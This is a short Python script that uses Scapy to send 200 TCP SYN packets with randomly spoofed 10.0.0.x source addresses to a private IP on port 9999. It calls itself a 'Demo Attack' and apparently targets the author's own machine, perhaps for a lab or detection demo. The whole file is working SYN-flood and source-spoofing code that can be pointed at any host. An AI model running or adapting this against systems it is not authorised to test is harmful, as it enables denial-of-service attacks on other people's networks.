from scapy.all import IP, TCP, send
import random

target = "192.168.0.6"   # ✅ YOUR REAL IP

print("🚀 Launching Demo Attack...")

for i in range(200):
    packet = IP(dst=target, src=f"10.0.0.{random.randint(1,254)}") / TCP(dport=9999, flags="S")
    send(packet, verbose=0)

print("✅ Attack Sent!")